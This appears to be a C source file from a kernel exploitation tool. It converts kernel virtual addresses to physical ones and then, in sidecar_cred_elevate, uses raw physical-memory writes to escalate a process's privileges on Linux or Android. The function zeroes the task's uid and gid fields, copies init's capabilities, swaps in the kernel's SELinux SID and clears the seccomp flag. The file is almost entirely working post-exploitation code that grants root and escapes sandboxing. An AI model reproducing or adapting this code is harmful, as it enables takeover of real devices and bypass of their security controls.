/* SPDX-License-Identifier: GPL-2.0-only */
#include "resident.h"

#define LINEAR_MAP_WINDOW 0x0000800000000000ull

static uint32_t sidecar_ctx_va_bits(const struct sidecar_sa_context *ctx) {
    if (ctx->anchors.va_bits == 39ull)
        return 39u;
    return 48u;
}

int sidecar_kva_to_phys(const struct sidecar_sa_context *ctx, uint64_t kva, uint64_t *pa_out) {
    if (!ctx || !pa_out)
        return SIDECAR_ERR_INVALID;
    uint64_t page_offset =
        ctx->page_offset != 0 ? ctx->page_offset : ctx->anchors.page_offset;
    if (kva < page_offset)
        return SIDECAR_ERR_FAULT;
    uint64_t offset = kva - page_offset;
    uint32_t va_bits = sidecar_ctx_va_bits(ctx);
    uint64_t window = 1ull << va_bits;
    if (offset >= window)
        return SIDECAR_ERR_FAULT;
    int64_t phys = (int64_t)offset + (int64_t)ctx->runtime_memstart_addr;
    if (phys < 0)
        return SIDECAR_ERR_FAULT;
    *pa_out = (uint64_t)phys;
    return SIDECAR_OK;
}

int sidecar_kva_to_phys_any(const struct sidecar_sa_context *ctx, uint64_t kva,
                            uint64_t *pa_out) {
    if (!ctx || !pa_out)
        return SIDECAR_ERR_INVALID;
    uint64_t image_size = ctx->anchors.image_size;
    if (kva >= ctx->runtime_text_va && kva - ctx->runtime_text_va < image_size) {
        *pa_out = ctx->kernel_phys_base + (kva - ctx->runtime_text_va);
        return SIDECAR_OK;
    }
    return sidecar_kva_to_phys(ctx, kva, pa_out);
}

static int guarded_write32(uint64_t pa, uint32_t value) {
    return sidecar_guarded_write32(pa, value) == 0 ? SIDECAR_OK : SIDECAR_ERR_FAULT;
}

static int guarded_write64(uint64_t pa, uint64_t value) {
    return sidecar_guarded_write64(pa, value) == 0 ? SIDECAR_OK : SIDECAR_ERR_FAULT;
}

int sidecar_cred_elevate(const struct sidecar_sa_context *ctx, uint64_t task_phys) {
    if (!ctx || !ctx->profile_ready)
        return SIDECAR_ERR_NO_PROFILE;
    const struct sidecar_kernel_profile *p = &ctx->profile;
    if (p->selinux_sid == SIDECAR_OFFSET_NONE || p->selinux_sid >= 256u)
        return SIDECAR_ERR_INVALID;

    if (p->task_real_cred == SIDECAR_OFFSET_NONE)
        return SIDECAR_ERR_INVALID;
    uint64_t cred_va = sidecar_phys_read64(task_phys + p->task_cred);
    uint64_t real_cred_va = sidecar_phys_read64(task_phys + p->task_real_cred);
    if (cred_va != real_cred_va)
        return SIDECAR_ERR_INVALID;
    uint64_t cred_pa = 0;
    if (sidecar_kva_to_phys_any(ctx, cred_va, &cred_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    if (sidecar_phys_read32(cred_pa + p->cred_usage) != 1u)
        return SIDECAR_ERR_USAGE;

    uint64_t init_cred_va = sidecar_phys_read64(ctx->init_task_phys + p->task_cred);
    uint64_t init_cred_pa = 0;
    if (sidecar_kva_to_phys_any(ctx, init_cred_va, &init_cred_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    uint64_t init_security_va = sidecar_phys_read64(init_cred_pa + p->cred_security);
    uint64_t init_security_pa = 0;
    if (sidecar_kva_to_phys_any(ctx, init_security_va, &init_security_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    uint32_t kernel_sid = sidecar_phys_read32(init_security_pa + p->selinux_sid);

    uint64_t security_va = sidecar_phys_read64(cred_pa + p->cred_security);
    uint64_t security_pa = 0;
    if (sidecar_kva_to_phys_any(ctx, security_va, &security_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;

    const uint16_t uid_offsets[] = {
        p->cred_uid,  p->cred_gid, p->cred_suid, p->cred_sgid, p->cred_euid,
        p->cred_egid, p->cred_fsuid, p->cred_fsgid,
    };
    for (size_t i = 0; i < sizeof(uid_offsets) / sizeof(uid_offsets[0]); i++) {
        if (uid_offsets[i] == SIDECAR_OFFSET_NONE)
            return SIDECAR_ERR_INVALID;
        int rc = guarded_write32(cred_pa + uid_offsets[i], 0);
        if (rc != SIDECAR_OK)
            return rc;
    }
    const uint16_t cap_offsets[] = {
        p->cred_cap_inheritable, p->cred_cap_permitted, p->cred_cap_effective,
        p->cred_cap_bset,        p->cred_cap_ambient,
    };
    for (size_t i = 0; i < sizeof(cap_offsets) / sizeof(cap_offsets[0]); i++) {
        if (cap_offsets[i] == SIDECAR_OFFSET_NONE)
            return SIDECAR_ERR_INVALID;
        uint64_t cap_value = sidecar_phys_read64(init_cred_pa + cap_offsets[i]);
        int rc = guarded_write64(cred_pa + cap_offsets[i], cap_value);
        if (rc != SIDECAR_OK)
            return rc;
    }
    int rc = guarded_write32(security_pa + p->selinux_sid, kernel_sid);
    if (rc != SIDECAR_OK)
        return rc;

    if ((p->flags & SIDECAR_PROFILE_FLAG_SKIP_SECCOMP) == 0 &&
        p->task_thread_info_flags != SIDECAR_OFFSET_NONE) {
        uint64_t flags_pa = task_phys + p->task_thread_info_flags;
        uint64_t flags = sidecar_phys_read64(flags_pa);
        flags &= ~(1ull << SIDECAR_TIF_SECCOMP_BIT);
        rc = guarded_write64(flags_pa, flags);
        if (rc != SIDECAR_OK)
            return rc;
    }
    return SIDECAR_OK;
}
